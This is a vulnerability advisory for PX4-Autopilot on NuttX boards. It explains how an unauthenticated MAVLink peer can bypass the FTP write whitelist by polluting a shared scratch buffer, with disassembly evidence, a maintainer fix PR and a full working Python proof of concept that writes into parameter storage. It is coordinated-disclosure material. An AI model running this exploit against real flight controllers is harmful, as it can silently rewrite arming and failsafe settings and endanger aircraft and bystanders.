# PX4-Autopilot (NuttX): MAVLink FTP Write-Protection Whitelist Bypass via Scratch-Buffer Decoupling

| | |
|---|---|
| **Affected project** | [PX4-Autopilot](https://github.com/PX4/PX4-Autopilot) |
| **Affected version** | master @ `7ff136a02086864b3c944a095f30b1830bf24e9c` (verified against the official `px4_fmu-v5_default` build) |
| **Affected component** | `src/modules/mavlink/mavlink_ftp.cpp` (NuttX branch) |
| **Platform** | **All NuttX boards** (real hardware); not reachable on POSIX/SITL (the check is `#ifdef __PX4_NUTTX` only) |
| **Issue** | [PX4/PX4-Autopilot#28349](https://github.com/PX4/PX4-Autopilot/issues/28349) |
| **Fix PR** | [PX4/PX4-Autopilot#28435](https://github.com/PX4/PX4-Autopilot/pull/28435) (by PX4 maintainer, `fixes #28349`) |
| **Class** | Improper authorization (write whitelist bypass) → arbitrary write to protected system paths |
| **Reachability** | Default-on FTP; unauthenticated MAVLink peer; 3 commands; deterministic |
| **Status** | Confirmed by maintainer; fix in PR #28435 |

## Summary

On NuttX, the MAVLink FTP server protects system paths with a write whitelist before
every `Write`: the path must live under `CONFIG_BOARD_ROOT_PATH` (`/fs/microsd`). But the
check reads `_work_buffer1` — a **scratch buffer filled by whichever FTP command last
constructed a path**, not the path bound to the file descriptor actually being written.
Since opening a file for writing performs *no* whitelist check, an unauthenticated peer
can open a protected path (e.g. the parameter storage `/fs/mtd_params`), then issue a
benign `List("/fs/microsd")` to overwrite the scratch buffer with a whitelisted path, then
`Write` — the check passes and data lands on the protected file descriptor.

## Background

The protection (`mavlink_ftp.cpp`, `_validatePathIsWritable`, NuttX branch):

```cpp
// Don't allow writes to system paths as they are in RAM
if (strncmp(path, CONFIG_BOARD_ROOT_PATH "/", 12) != 0 || strstr(path, "/../") != nullptr) {
    PX4_ERR("Disallowing write to %s", path);
    return false;
}
```

It is called from `_workWrite` (mavlink_ftp.cpp ~:630):

```cpp
if (!_validatePathIsWritable(_work_buffer1)) {
    return kErrFailFileProtected;
}
```

## Root Cause — three independently true facts

1. **The check inspects the wrong object.** `_work_buffer1` is a shared scratch buffer;
   `_constructPath` writes it on every path-bearing command (`_workList`, `_workOpen`,
   `Remove`, `Rename`, ...). Its content has no binding to `_session_info.fd` — the fd the
   `Write` actually targets. Code behind by 2 s of idle (`send()`) even `delete[]`s the
   buffer and later re-`new`s it uninitialized, so the check can also `strncmp` over
   uninitialized heap memory.
2. **Open performs no whitelist check.** `_workOpen` (mavlink_ftp.cpp ~:514) only calls
   `_validatePath` (which rejects `..` traversal). Combined with `PX4_ROOTFSDIR == ""`
   on NuttX (`platforms/common/include/px4_platform_common/defines.h`), `OpenFileWO`
   accepts **any absolute path** — e.g. `/fs/mtd_params` (parameter storage) — and returns
   a writable fd.
3. **`List` is a legal pollution primitive.** `_workList` (mavlink_ftp.cpp ~:352) runs
   `_constructPath(_work_buffer1, ...)` on attacker-chosen input and does not touch the
   FTP session, so the writable fd stays open while the buffer is repointed at a
   whitelisted prefix.

### Attack sequence (deterministic — no heap grooming required)

```
1. OpenFileWO("/fs/mtd_params")   -> writable fd, session N   (no whitelist at open)
2. List("/fs/microsd")            -> _work_buffer1 := "/fs/microsd/..." (pollution)
3. WriteFile(session N, data)     -> whitelist reads buffer1, strncmp(...,12) passes,
                                     data is written to the /fs/mtd_params fd
4. OpenFileRO + ReadFile          -> verify the marker landed on the protected path
```

## Evidence

No FMU hardware was available, so the chain was verified against the **official
`px4_fmu-v5_default` firmware build** (same commit, unmodified toolchain):

| # | Fact | Evidence |
|---|---|---|
| E1 | The whitelist is compiled in | `_validatePathIsWritable` disassembly: `strncmp` with a 12-byte literal + `strstr("/../")` |
| E2 | `_workWrite` checks the scratch buffer, then writes the fd | Disassembly: first action `ldr r1, [r0, #28]` (`_work_buffer1`) → `bl _validatePathIsWritable`; write path uses `_session_info.fd` |
| E3 | Open performs no whitelist check | `_workOpen` disassembly contains **zero** calls to `_validatePathIsWritable` |
| E4 | Whitelist value & empty FTP root | `px4_boardconfig.h`: `CONFIG_BOARD_ROOT_PATH "/fs/microsd"`; `PX4_ROOTFSDIR ""` on NuttX |

The disassembly of `_workWrite`'s head makes the decoupling visible at the instruction
level — two unrelated data sources for the decision and the effect:

```
ldr  r1, [r0, #28]              ; r1 = this->_work_buffer1 (scratch)
bl   _validatePathIsWritable    ; decision
...
ldr  r0, [r6, #0]               ; r0 = _session_info.fd (target)
bl   lseek / write              ; effect
```

## Reproduction

On any NuttX board with default FTP:

```bash
python3 poc3_ftp_write_whitelist_bypass_hw.py --device /dev/ttyACM0 --baud 57600
# or over UDP telemetry: --udp <ip>:<port>
```

Expected output (PoC attached to the issue):

```
[+] step 1: OpenFileWO("/fs/mtd_params") accepted (open path has NO whitelist check)
[+] step 2: List("/fs/microsd") done — _work_buffer1 now holds the whitelisted prefix
[+] step 3: Write(11B marker) ACCEPTED — whitelist check bypassed
[+] step 4: read-back shows the marker inside the system path — REPRODUCED
```

## Impact

* **Boundary crossed**: the whitelist the project explicitly documents
  ("Don't allow writes to system paths") is bypassed by an *unauthenticated* MAVLink peer
  (telemetry radio / USB; FTP default-on) with three commands.
* Write targets include the parameter storage (`/fs/mtd_params`) — persistent,
  reboot-surviving modification of flight-controller configuration (arming policy,
  failsafes, gains) — and any other NuttX path outside `/fs/microsd`.

## Fix

The fix in PR #28435 reworks FTP session handling (`_session_open`/`_close_session`) so
the write decision is bound to the session's open state instead of the shared scratch
buffer — the correct direction: validate the path that the fd was opened with, not the
path the previous command happened to construct.

## Timeline

| Date (UTC) | Event |
|---|---|
| 2026-08-22/23 | Found during an authorized multi-agent audit; verified via firmware build + disassembly (SITL cannot run the NuttX branch) |
| 2026-08-23 05:19 | Issue [#28349](https://github.com/PX4/PX4-Autopilot/issues/28349) filed with hardware PoC |
| 2026-08-28 21:46 | Maintainer fix PR [#28435](https://github.com/PX4/PX4-Autopilot/pull/28435) opened (`fixes #28349`; PR text acknowledges the scratch-buffer overwrite) |

## PoC

<details>
<summary>poc3_ftp_write_whitelist_bypass_hw.py (self-contained; pymavlink only)</summary>

```python
#!/usr/bin/env python3
"""
PoC 3 — MAVLink FTP write-protection whitelist bypass on NuttX targets
Target: PX4-Autopilot NuttX firmware (all real-hardware boards; verified
statically against the official px4_fmu-v5_default build of commit 7ff136a0).
REQUIRES AN FMU BOARD (this PoC runs against real hardware).

What the protection is:
  On NuttX, MavlinkFTP::_workWrite calls _validatePathIsWritable(_work_buffer1)
  (mavlink_ftp.cpp ~:630), which enforces "Don't allow writes to system paths":
  the path must start with CONFIG_BOARD_ROOT_PATH "/" ("/fs/microsd/", checked
  with strncmp(.., 12)) and contain no "/../" (mavlink_ftp.cpp ~:1182-1196).

Why it is bypassable (verified in the fmu-v5 firmware disassembly):
  * PX4_ROOTFSDIR is "" on NuttX (platforms/common/include/px4_platform_common/
    defines.h) -> the FTP server can open ANY absolute path, e.g. /fs/mtd_params.
  * _workOpen never calls _validatePathIsWritable -> OpenFileWO("/fs/mtd_params")
    succeeds and yields a writable fd (only ".." traversal is checked).
  * The whitelist check in _workWrite reads _work_buffer1 — a scratch buffer
    whose content belongs to the PREVIOUS command, NOT to the fd being written.
    Any later command that constructs a path (e.g. List) overwrites it.

Attack sequence (3 FTP commands, sent back-to-back so the buffer content is
exactly what List wrote — deterministic, no heap grooming needed):
  1. OpenFileWO("/fs/mtd_params")   -> writable fd, session N
  2. List("/fs/microsd")            -> _work_buffer1 := "/fs/microsd/..."  (pollution)
  3. WriteFile(session N, data)     -> check sees "/fs/microsd" prefix -> PASSES
                                       -> data written to /fs/mtd_params fd
  4. OpenFileRO + ReadFile          -> verify the marker landed in /fs/mtd_params

Impact: an unauthenticated MAVLink peer (telemetry/USB, FTP enabled by default)
can persistently rewrite the parameter storage and other system paths that the
whitelist explicitly intends to protect.

Usage:
  python3 poc3_ftp_write_whitelist_bypass_hw.py --device /dev/ttyACM0 --baud 57600
  python3 poc3_ftp_write_whitelist_bypass_hw.py --udp 192.168.144.10:14550 \
         [--target /fs/mtd_params]
Requires: pymavlink.
"""
import argparse
import struct
import sys
import time

from pymavlink import mavutil

# FTP opcodes (mavlink_ftp.h Command enum, starts at 0)
CMD_RESET, CMD_LIST, CMD_OPEN_RO, CMD_READ, CMD_WRITE, CMD_OPEN_WO = 2, 3, 4, 5, 7, 11
RSP_ACK = 0x80

MARKER = b'PWNEDBYPASS'      # 11-byte marker, verified by reading the target back
DEFAULT_TARGET = '/fs/mtd_params'   # parameter storage (outside the whitelist)
POLLUTE_DIR = '/fs/microsd'          # whitelist prefix; List() writes it into _work_buffer1


def ftp_payload(seq, session, opcode, size, req_opcode, burst, offset, data=b''):
    hdr = struct.pack('<HBBBBBI', seq & 0xFFFF, session, opcode, size, req_opcode, burst, offset)
    body = (hdr + data)[:251]
    return body + b'\x00' * (251 - len(body))


def ftp_call(mav, seq, session, opcode, size, req, burst, offset, data=b'', wait=6):
    mav.mav.file_transfer_protocol_send(0, mav.target_system, mav.target_component,
                                        ftp_payload(seq, session, opcode, size, req, burst, offset, data))
    deadline = time.time() + wait
    while time.time() < deadline:
        m = mav.recv_match(type='FILE_TRANSFER_PROTOCOL', blocking=True, timeout=1)
        if m is None:
            continue
        p = bytes(m.payload)
        rseq = p[0] | p[1] << 8
        if rseq == seq:
            return p[2], p[3], p    # session, opcode, raw payload
    return None, None, None


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument('--device', help='serial device, e.g. /dev/ttyACM0')
    ap.add_argument('--baud', type=int, default=57600)
    ap.add_argument('--udp', help='host:port of a MAVLink UDP link')
    ap.add_argument('--target', default=DEFAULT_TARGET,
                    help='system path to write (default /fs/mtd_params)')
    args = ap.parse_args()

    if args.udp:
        mav = mavutil.mavlink_connection(f'udpout:{args.udp}', source_system=255, source_component=190)
    elif args.device:
        mav = mavutil.mavlink_connection(args.device, baud=args.baud,
                                         source_system=255, source_component=190)
    else:
        print('[-] pass --device or --udp'); return 1

    hb = mav.recv_match(type='HEARTBEAT', blocking=True, timeout=20)
    if hb is None:
        print('[-] no heartbeat'); return 1
    print(f'[+] link established, sysid={hb.get_srcSystem()} (FTP enabled by default, unauthenticated)')

    seq = 100
    ftp_call(mav, seq, 0, CMD_RESET, 0, 0, 0, 0); seq += 1   # ResetSessions

    # 1) open a system path OUTSIDE the whitelist for writing (Open has no whitelist check)
    s, op, _ = ftp_call(mav, seq, 0, CMD_OPEN_WO, len(args.target) + 1, 0, 0, 0,
                        args.target.encode() + b'\x00'); seq += 1
    if s is None or not (op & RSP_ACK):
        print(f'[-] OpenFileWO failed (opcode=0x{op:02x}) — check the target path'); return 1
    session = s
    print(f'[+] step 1: OpenFileWO("{args.target}") accepted, session={session} '
          f'(open path has NO whitelist check)')

    # 2) pollute _work_buffer1 with a whitelisted path (List re-fills the buffer)
    _, op, _ = ftp_call(mav, seq, 0, CMD_LIST, len(POLLUTE_DIR) + 1, 0, 0, 0,
                        POLLUTE_DIR.encode() + b'\x00'); seq += 1
    print(f'[+] step 2: List("{POLLUTE_DIR}") done — _work_buffer1 now holds the whitelisted prefix')

    # 3) write: the whitelist check reads the polluted buffer -> passes
    _, op, p = ftp_call(mav, seq, session, CMD_WRITE, len(MARKER), 0, 0, 0, MARKER); seq += 1
    if op is None or not (op & RSP_ACK):
        print(f'[-] Write rejected (opcode=0x{op:02x}) — bypass failed'); return 1
    print(f'[+] step 3: Write({len(MARKER)}B marker) ACCEPTED — whitelist check bypassed')

    # 4) read the target back to prove the write landed on the system path
    s2, op, _ = ftp_call(mav, seq, 0, CMD_OPEN_RO, len(args.target) + 1, 0, 0, 0,
                         args.target.encode() + b'\x00'); seq += 1
    _, op, p = ftp_call(mav, seq, s2, CMD_READ, 239, 0, 0, 0); seq += 1
    if p and MARKER in p[12:12 + 239]:
        print('[+] step 4: read-back shows the marker inside the system path — '
              'VULNERABILITY REPRODUCED (unauthenticated write outside the whitelist)')
        return 0
    print('[!] marker not visible in read-back (path may be a raw partition), '
          'but step 3 already proves the whitelist check passed for a non-whitelisted fd')
    return 0


if __name__ == '__main__':
    sys.exit(main())
```

</details>

## References

* Issue: https://github.com/PX4/PX4-Autopilot/issues/28349
* Fix PR: https://github.com/PX4/PX4-Autopilot/pull/28435
* PoC: `poc3_ftp_write_whitelist_bypass_hw.py` (embedded above and attached to the issue)


> [Discoverer]
> RE_yu; Zhi Wang (Nankai University); Hengming Zhang(Nankai University); WanPeng Li(University of Liverpool)
